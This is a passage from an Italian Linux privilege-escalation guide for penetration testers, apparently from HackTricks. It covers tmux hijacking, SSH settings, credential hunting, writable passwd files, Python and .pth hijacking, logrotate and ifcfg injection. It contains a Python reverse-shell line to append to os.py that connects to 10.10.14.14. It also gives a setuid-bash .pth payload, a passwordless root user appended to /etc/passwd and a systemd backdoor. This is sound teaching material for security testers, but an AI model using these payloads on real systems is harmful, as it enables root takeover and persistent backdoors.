![Percorsi dei socket (alcuni sistemi espongono uno come collegamento simbolico dell’altro) - dirottamento delle sessioni tmux: tmux -S /tmp/dev sess ls Elencare le sessioni usando quel socket; è possibile avviare una sessione tmux su quel socket...](<../../images/image (837).png>)

**Collegarsi a una sessione**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Consulta **la macchina Valentine di HTB** per un esempio.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>PRNG prevedibile di OpenSSL in Debian - CVE-2008-0166

Le chiavi generate con versioni vulnerabili di OpenSSL di Debian o derivate durante il periodo storico di vulnerabilità potrebbero avere una casualità prevedibile; la distribuzione attuale dell’host o la versione corretta di OpenSSL non permettono di stabilire come sia stata generata una chiave precedente. Verifica la **chiave specifica** confrontandola con un elenco storico di chiavi compromesse adeguato e controllane la provenienza. Il [manuale di `ssh-vulnkey` di Debian](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) descrive la verifica delle chiavi pubbliche e di `authorized_keys`, mentre [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) documenta la correzione di OpenSSL. Una voce in `authorized_keys` di un account privilegiato è una pista per l’escalation solo se è possibile recuperare la chiave privata corrispondente e la configurazione SSH effettiva continua ad accettare tale chiave per quell’account; una chiave **host** debole non è di per sé una credenziale di accesso. Sostituisci le chiavi compromesse e rimuovi le vecchie autorizzazioni.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Valori di configurazione SSH interessanti

- **PasswordAuthentication:** specifica se è consentita l’autenticazione tramite password. Il valore predefinito di OpenSSH upstream è `yes`; la configurazione della distribuzione può sovrascriverlo.
- **PubkeyAuthentication:** specifica se è consentita l’autenticazione con chiave pubblica. Il valore predefinito è `yes`.
- **PermitEmptyPasswords**: quando è consentita l’autenticazione tramite password, specifica se il server consente l’accesso agli account con password vuota. Il valore predefinito è `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>File di controllo degli accessi

Questi file influiscono su chi può accedere e in che modo:

- **`/etc/nologin`**: se presente, impedisce l’accesso agli utenti non root e ne visualizza il messaggio.
- **`/etc/securetty`**: limita dove root può accedere (elenco di TTY consentiti).
- **`/etc/motd`**: messaggio visualizzato dopo l'accesso (può rivelare informazioni sull'ambiente o sulla manutenzione).

### PermitRootLogin

Specifica se root può accedere tramite SSH. Il valore predefinito di OpenSSH upstream è `prohibit-password`; la configurazione della distribuzione può modificarlo. Valori possibili:

- `yes`: root può accedere con password e chiave privata
- `without-password` o `prohibit-password`: root può accedere solo con una chiave privata
- `forced-commands-only`: root può accedere solo usando una chiave privata e se sono specificate le opzioni dei comandi
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Autorità di certificazione attendibili per gli utenti SSH

`TrustedUserCAKeys` specifica le chiavi pubbliche di cui sshd si fida per firmare i certificati **utente** . Se la chiave CA privata corrispondente è leggibile da un utente con privilegi inferiori, verifica chi può ottenere un certificato e per quali principal dell'account può essere autenticato. `AuthorizedPrincipalsFile` o `AuthorizedPrincipalsCommand` possono limitare i nomi accettati; se nessuna delle due opzioni è configurata, il certificato deve contenere il nome dell'account di destinazione. `PermitRootLogin prohibit-password` blocca l'autenticazione di root tramite password, ma può comunque consentire quella tramite certificato. La sola esposizione del percorso di una chiave non dimostra che sia possibile accedere: verifica la coppia di chiavi pubblica/privata, le regole `Match` effettive, i criteri dell'account, la passphrase della chiave, la revoca e gli algoritmi di firma accettati. Non includere i dati delle chiavi private nell'output dell'enumerazione. Consulta il [manuale di configurazione del server OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Una chiave CA privata può essere utilizzabile anche **senza essere leggibile** dall'utente corrente, se una regola di delega dei privilegi consente a tale utente di invocare, senza restrizioni, un [firmatario di certificati come `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) con l'identità del proprietario della chiave. Metti in relazione il comando e gli argomenti esatti consentiti con l'accesso del firmatario alla chiave, la CA pubblica considerata attendibile dalla configurazione effettiva di sshd, il principal accettato per l'account di destinazione, la validità del certificato e i criteri di accesso di tale account. Un comando di firma delegato o un file CA attendibile, da solo, non dimostra la possibilità di accedere a un altro account; non firmare un certificato di prova durante un'enumerazione passiva.

Per il percorso separato di attendibilità CA per singolo account, consulta [Confusione dei delimitatori dei principal dei certificati SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### AuthorizedKeysFile

Specifica i file che contengono le chiavi pubbliche utilizzabili per l'autenticazione degli utenti. Può contenere token come `%h`, che verranno sostituiti con la directory home. **È possibile indicare percorsi assoluti** (che iniziano con `/`) oppure **percorsi relativi alla directory home dell'utente**. Ad esempio:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Questa configurazione indica che, se provi ad accedere con la chiave **privata** dell'utente «**testusername**», ssh confronterà la chiave pubblica della tua chiave con quelle presenti in `/home/testusername/.ssh/authorized_keys` e `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

L'inoltro dell'agente SSH consente di **usare le chiavi SSH locali invece di lasciare le chiavi** (senza passphrase!) sul server. In questo modo potrai **passare** tramite SSH **a un host** e da lì **passare a un altro** host **usando** la **chiave** che si trova nel tuo **host iniziale**.

Devi impostare questa opzione in `$HOME/.ssh.config` così:

```
Host example.com
  ForwardAgent yes
```

Tieni presente che se `Host` è `*` ogni volta che l’utente passa a un computer diverso, quell’host potrà accedere alle chiavi (il che costituisce un problema di sicurezza).

Il file `/etc/ssh_config` può **sovrascrivere** queste **opzioni** e consentire o negare questa configurazione.\
Il file `/etc/sshd_config` può **consentire** o **negare** il forwarding di ssh-agent tramite la parola chiave `AllowAgentForwarding` (consentito per impostazione predefinita).

Se scopri che l’inoltro dell’agente è configurato in un ambiente, leggi la pagina seguente, perché **potresti riuscire a sfruttarlo per aumentare i privilegi**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>File interessanti

### <span class="translation-source-anchor" id="profiles-files"></span>File dei profili

Il file `/etc/profile` e i file in `/etc/profile.d/` sono **script eseguiti quando un utente avvia una nuova shell**. Pertanto, se riesci a **scriverne o modificarne uno, puoi aumentare i privilegi**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Se trovi script di profilo insoliti, dovresti controllarli per individuare **informazioni sensibili**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>File passwd/shadow

A seconda del sistema operativo, i file `/etc/passwd` e `/etc/shadow` potrebbero avere nomi diversi o potrebbe esisterne una copia di backup. Pertanto, si consiglia di **individuarli tutti** e **verificare se è possibile leggerli** per vedere **se contengono hash** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

In alcuni casi è possibile trovare **hash di password** nel file `/etc/passwd` (o equivalente).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>File /etc/passwd scrivibile

Per prima cosa, genera una password con uno dei comandi seguenti.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Quindi aggiungi l’utente `hacker` e inserisci la password generata.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Ad esempio: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Ora puoi usare il comando `su` con `hacker:hacker`

In alternativa, puoi usare le righe seguenti per aggiungere un utente fittizio senza password.\
ATTENZIONE: potresti ridurre il livello di sicurezza attuale della macchina.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

NOTA: sulle piattaforme BSD, `/etc/passwd` si trova in `/etc/pwd.db` e `/etc/master.passwd`; inoltre, `/etc/shadow` è rinominato `/etc/spwd.db`.

Dovresti verificare se puoi **scrivere in alcuni file sensibili**. Ad esempio, puoi scrivere in qualche **file di configurazione di un servizio**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Ad esempio, se la macchina esegue un server **Tomcat** e puoi **modificare il file di configurazione del servizio Tomcat in /etc/systemd/,** puoi modificare le righe:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

La tua backdoor verrà eseguita al successivo avvio di Tomcat.

### <span class="translation-source-anchor" id="check-folders"></span>Controlla le cartelle

Le seguenti cartelle potrebbero contenere backup o informazioni interessanti: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Probabilmente non riuscirai a leggere l’ultima, ma prova).

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>File in posizioni insolite o di proprietà dell’utente

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>File modificati negli ultimi minuti

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>File di database SQLite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Per i database delle applicazioni leggibili, esamina i nomi delle tabelle e delle colonne alla ricerca di nomi utente e hash delle password. Trovare un hash, recuperarne la password e dimostrarne il riutilizzo per un account locale sono passaggi distinti; una generica stringa esadecimale di 32 caratteri non basta per dedurre che si tratti di MD5 o che consenta l'accesso a un account.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, file docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Se la cronologia leggibile della shell contiene un comando `sudo` seguito da una breve riga simile a una password, esamina manualmente le righe circostanti. Una password inserita nel normale prompt di `sudo` non viene salvata nella cronologia della shell; la riga successiva è solo un possibile input accidentale nella shell, non la prova che la password sia valida. Il marcatore `.sudo_as_admin_successful` registra un utilizzo precedente, non l'autorizzazione attuale.

### <span class="translation-source-anchor" id="hidden-files"></span>File nascosti

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Script/binari nel PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**File web**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Backup**

Esamina i file leggibili all'interno delle directory di backup, oltre ai file i cui **nomi** contengono `backup`: un archivio con un nome poco indicativo o un'estensione che segnala la cifratura può comunque esporre vecchi dati dell'applicazione. Un archivio cifrato è soltanto un possibile caso di esposizione. Il recupero della password, l'ispezione dei contenuti, il recupero di un hash dell'applicazione e il riutilizzo di quella password per un account Unix sono passaggi distinti da verificare; la presenza di un hash in un archivio non dimostra la possibilità di accesso a un account locale.

Anche i backup leggibili delle macchine virtuali meritano la stessa verifica. Una configurazione VirtualBox `.vbox` può identificare le immagini `.vdi` collegate e contenere metadati delle chiavi dei dischi cifrati; [VirtualBox documenta che la chiave dati cifrata è memorizzata nella configurazione della macchina virtuale](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Per esaminare il disco offline, è necessario poter accedere sia alla configurazione sia all'immagine. Un volume guest può avere un proprio [livello di cifratura LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), che richiede una chiave distinta. Anche dopo una decifratura autorizzata, vecchi script o file di configurazione potrebbero contenere una password; prima di considerarla una via di escalation dei privilegi locale, accertati che la credenziale sia ancora valida per un account host e che la relativa policy `sudo` consenta di eseguire un comando con privilegi elevati. Fai l'inventario dei percorsi e dei permessi senza copiare, decifrare o montare le immagini durante l'enumerazione passiva.

Quando esamini un archivio leggibile, elenca i nomi dei file contenuti prima di estrarre qualsiasi elemento: potrebbero essere presenti file di autenticazione nascosti, materiale per il recupero dei codici o chiavi SSH, anche se le copie attive sono protette. I nomi dei file forniscono solo un indizio; verifica separatamente il materiale e l'eventuale riutilizzo degli account.

Dai la priorità agli **archivi leggibili di proprietà di un altro utente** nelle directory di backup, in particolare agli archivi di proprietà di root e a quelli accessibili tramite l'appartenenza a un gruppo. Un vecchio archivio può contenere un file di configurazione o un segreto di autenticazione anche quando la copia attiva è protetta. Per un'interfaccia utente locale per i backup, come [Backrest](https://garethgeorge.github.io/backrest/), verifica l'account effettivo del servizio e se un utente con privilegi inferiori può leggere la sua configurazione o autenticarsi all'interfaccia. I suoi [hook](https://garethgeorge.github.io/backrest/docs/hooks) e la sua [interfaccia dei comandi restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) possono operare con i privilegi del demone relativi a file e comandi; un listener in loopback, da solo, non determina l'impatto. Il `passwordBcrypt` di Backrest è un hash bcrypt codificato in base64 nel suo [codice di autenticazione](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), non una password in testo normale. Verifica l'identità del servizio, la validità delle credenziali e l'accesso al piano o al repository pertinente prima di considerare un archivio esposto o un'interfaccia utente come un confine di privilegi.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>File noti che contengono password

Leggi il codice di [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS): cerca **diversi file potenzialmente contenenti password**.\
**Un altro strumento interessante** che puoi usare a questo scopo è: [**LaZagne**](https://github.com/AlessandroZ/LaZagne), un'applicazione open source utilizzata per recuperare numerose password memorizzate su un computer locale Windows, Linux o Mac.

Se `/etc/guacamole/guacamole.properties` è leggibile, esamina le impostazioni di connessione al database `mysql-*`, `postgresql-*` o `sqlserver-*`. Se l'account è autorizzato a leggere le tabelle JDBC di Guacamole, `guacamole_connection_parameter` può contenere valori salvati di `username`, `password`, `private-key` o `passphrase` SSH. Inizia dagli ID delle connessioni e dai nomi dei parametri, quindi esamina solo le righe pertinenti; un valore salvato potrebbe essere un token dinamico o un riferimento a un vault, anziché un segreto riutilizzabile. Vedi lo [schema JDBC di Guacamole](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) e i [parametri di connessione SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

Il [gestore di password pswm](https://github.com/Julynx/pswm#usage) archivia per impostazione predefinita un vault crittografato in `~/.local/share/pswm/pswm`. Se il vault di un altro utente è visibile, controllane la proprietà e verifica che il tuo account possa effettivamente leggerlo. Il solo percorso del vault non rivela le credenziali: recuperare la password principale, trovare una password di account riutilizzabile e confermare i privilegi di quell'account sono passaggi distinti.

Il [database predefinito di Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) è `~/.passpie/`, con un portachiavi `.keys` e file di credenziali crittografati `.pass` nelle directory dei gruppi. Una directory del database visibile è solo un indizio sul percorso: verifica di poter accedere alla chiave e alla voce crittografata pertinente, dell'eventuale passphrase principale richiesta e che le credenziali recuperate appartengano a un account con privilegi superiori. Passpie supporta anche [percorsi personalizzati per il database](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), quindi il percorso predefinito non è esaustivo. L'enumerazione automatizzata dovrebbe elencare i metadati senza esportare credenziali né stampare materiale delle chiavi.

### <span class="translation-source-anchor" id="logs"></span>Registri

Se puoi leggere i log, potresti trovare al loro interno **informazioni interessanti o riservate**. Più il log è strano, più sarà interessante (probabilmente).\
Inoltre, alcuni **log di audit** configurati in modo «**errato**» (con backdoor?) potrebbero consentire di **registrare password** nei log di audit, come spiegato in questo articolo: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Per **leggere i log, il gruppo** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) è molto utile.

### <span class="translation-source-anchor" id="shell-files"></span>File di shell

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Ricerca/regex generica di credenziali

Dovresti anche cercare file che contengono la parola «**password**» nel **nome** o nel **contenuto**, e cercare IP e indirizzi email nei log, oppure espressioni regolari per hash.\
Non elencherò qui come fare tutto questo, ma se ti interessa puoi consultare gli ultimi controlli eseguiti da [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>File scrivibili

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Hijacking delle librerie Python

Se sai **dove** verrà eseguito uno script Python e **puoi scrivere all'interno** di quella cartella oppure **modificare le librerie Python**, puoi modificare la libreria del sistema operativo e inserirvi una backdoor (se puoi scrivere nella directory in cui verrà eseguito lo script Python, copia e incolla la libreria os.py).

Per **inserire una backdoor nella libreria** , aggiungi la seguente riga alla fine della libreria os.py (modifica IP e PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>File `.pth` scrivibili elaborati da `site.addsitedir()`

Non considerare `site.addsitedir(DIR)` equivalente a `sys.path.append(DIR)`. Elabora anche ogni file `*.pth` in `DIR`. Una riga che inizia con `import` seguito da uno spazio o da una tabulazione viene eseguita come codice Python. Le righe contenenti percorsi vengono invece risolte relativamente alla directory del sito e aggiunte solo se i percorsi esistono.<sup>[[38]](#references)</sup>

Questo comporta un'escalation dei privilegi quando un programma Python autorizzato da sudo o comunque privilegiato chiama `site.addsitedir()` su una directory scrivibile dall'utente corrente o da uno dei suoi gruppi. Il codice `.pth` viene eseguito mentre il programma privilegiato configura il proprio percorso di importazione, prima di avviare la normale operazione.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Il contenuto eseguibile di `.pth` deve stare su una sola riga, ma i punti e virgola consentono di inserire più istruzioni. Per esempio, un percorso di esecuzione come root può creare una copia di Bash con setuid; avvia Bash con `-p` affinché mantenga il suo ID effettivo.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

L'opzione `-S` disabilita soltanto l'inizializzazione automatica di `site` da parte di Python. Non protegge un programma che importa esplicitamente `site` e chiama `site.addsitedir()`. Rimuovi dai percorsi di importazione privilegiati le directory scrivibili dagli aggressori e assicurati che la directory e i relativi file `.pth` siano di proprietà dell'amministratore privilegiato e scrivibili soltanto da quest'ultimo.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Sfruttamento di logrotate

Un processo `logrotate` privilegiato può creare una possibilità di scrittura di file tra utenti quando ruota effettivamente un log all'interno di una directory che un utente con privilegi inferiori può sostituire o reindirizzare durante la rotazione. Un log scrivibile, da solo, è soltanto un indizio. Verifica la regola attiva esatta e le sue direttive `create`, `olddir` e `su`; l'identità effettiva dello scheduler; i permessi di scrittura e di ricerca sulla directory padre del log; e se la versione installata e i criteri consentono di modificare la destinazione. Inoltre, una shell privilegiata avviata in seguito deve caricare il file risultante affinché la scrittura di un file di avvio si traduca nell'esecuzione di comandi. Esamina la pianificazione, la regola, la versione e il pacchetto, nonché i metadati dei percorsi, senza avviare una rotazione né tentare la race condition.

> [!TIP]
> Non considerare `3.18.0` o una qualsiasi stringa di versione, da sola, come soglia che determina la sfruttabilità. Il [registro delle modifiche upstream](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) documenta l'introduzione di protezioni per directory e link simbolici in più versioni, e le distribuzioni possono includere le correzioni tramite backport. Il [manuale upstream](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) raccomanda `su` quando root ruota log in directory controllate da utenti non privilegiati; verifica la regola effettiva e il comportamento reale.

Informazioni più dettagliate sulla vulnerabilità sono disponibili in questa pagina: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Puoi sfruttare questa vulnerabilità con [**logrotten**](https://github.com/whotwagner/logrotten).

Questa vulnerabilità è molto simile a [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(log di nginx),** quindi, ogni volta che scopri di poter modificare i log, verifica chi li gestisce e se puoi elevare i privilegi sostituendoli con collegamenti simbolici.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Riferimento alla vulnerabilità:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Un file `ifcfg-*` è un indizio da approfondire quando un utente con privilegi inferiori può crearlo o modificarlo **e** un percorso privilegiato di attivazione della rete leggerà proprio quel file. Verifica i permessi effettivi del file e della directory, l'interfaccia selezionata, l'implementazione di `ifup`/`ifdown` installata e chi la invoca. Un file scrivibile da solo non provoca l'esecuzione. La [guida al networking di RHEL 7 di Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) distingue gli script di rete legacy da NetworkManager: quest'ultimo non attiva di per sé i primi. [La documentazione di RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) specifica che, per impostazione predefinita, `ifup`/`ifdown` usano NetworkManager, mentre il pacchetto legacy facoltativo fornisce script shell.

Su un sistema che utilizza effettivamente gli script legacy con privilegi elevati, un'assegnazione `ifcfg-*` letta dalla shell senza virgolette, come `NAME=`, può oltrepassare il confine di esecuzione del codice. Verifica il parser, il valore e il percorso di attivazione specifici; non dedurre l'interpretazione della shell dal nome del file o dalla presenza di NetworkManager. Un wrapper autorizzato tramite sudo che scrive l'input del chiamante in un file `ifcfg-*` e poi invoca il `ifup` legacy costituisce un percorso distinto verso questo confine, anche quando il chiamante non può modificare direttamente il file.

Ad esempio: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Nota lo spazio tra Network e /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd e rc.d**

La directory `/etc/init.d` ospita gli **script** di System V init (SysVinit), il **classico sistema di gestione dei servizi Linux**. Include script per `start`, `stop`, `restart` e talvolta `reload` i servizi. Questi possono essere eseguiti direttamente o tramite collegamenti simbolici presenti in `/etc/rc?.d/`. Nei sistemi Redhat è disponibile un percorso alternativo: `/etc/rc.d/init.d`.

`/etc/init`, invece, è associata a **Upstart**, un sistema più recente di **gestione dei servizi** introdotto da Ubuntu, che utilizza file di configurazione per le attività di gestione dei servizi. Nonostante il passaggio a Upstart, gli script SysVinit continuano a essere usati insieme alle configurazioni Upstart grazie a un livello di compatibilità di Upstart.

**systemd** si afferma come moderno gestore di inizializzazione e dei servizi, offrendo funzionalità avanzate come l'avvio dei demoni su richiesta, la gestione dell'automount e le istantanee dello stato del sistema. Organizza i file in `/usr/lib/systemd/` per i pacchetti della distribuzione e in `/etc/systemd/system/` per le modifiche dell'amministratore, semplificando l'amministrazione del sistema.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Altri trucchi

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Escalation dei privilegi tramite NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Evasione dalle shell con restrizioni


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Framework di rooting per Android: abuso del canale manager

I framework di rooting per Android intercettano comunemente una chiamata di sistema per esporre le funzionalità privilegiate del kernel a un manager in spazio utente. Un'autenticazione debole del manager (ad es. controlli della firma basati sull'ordine degli FD o schemi di password inadeguati) può consentire a un'app locale di spacciarsi per il manager e ottenere i privilegi di root su dispositivi già sottoposti a rooting. Scopri di più e consulta i dettagli dello sfruttamento qui:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Individuazione dei servizi VMware Tools tramite esecuzione basata su regex con escalation locale dei privilegi (LPE) (CWE-426, CVE-2025-41244)

L'individuazione dei servizi basata su regex in VMware Tools/Aria Operations può estrarre il percorso di un binario dalle righe di comando dei processi ed eseguirlo con -v in un contesto privilegiato. Pattern permissivi (ad es. che usano \S) possono corrispondere a listener predisposti da un utente malintenzionato in posizioni scrivibili (ad es. /tmp/httpd), causando l'esecuzione come root (CWE-426, percorso di ricerca non attendibile).<sup>[[27]](#references)</sup>

Scopri di più e consulta qui un pattern generalizzato applicabile ad altri stack di individuazione e monitoraggio:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Protezioni di sicurezza del kernel

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Más ayuda

[Binarios estáticos de Impacket](https://github.com/ropnop/impacket_static_binaries)

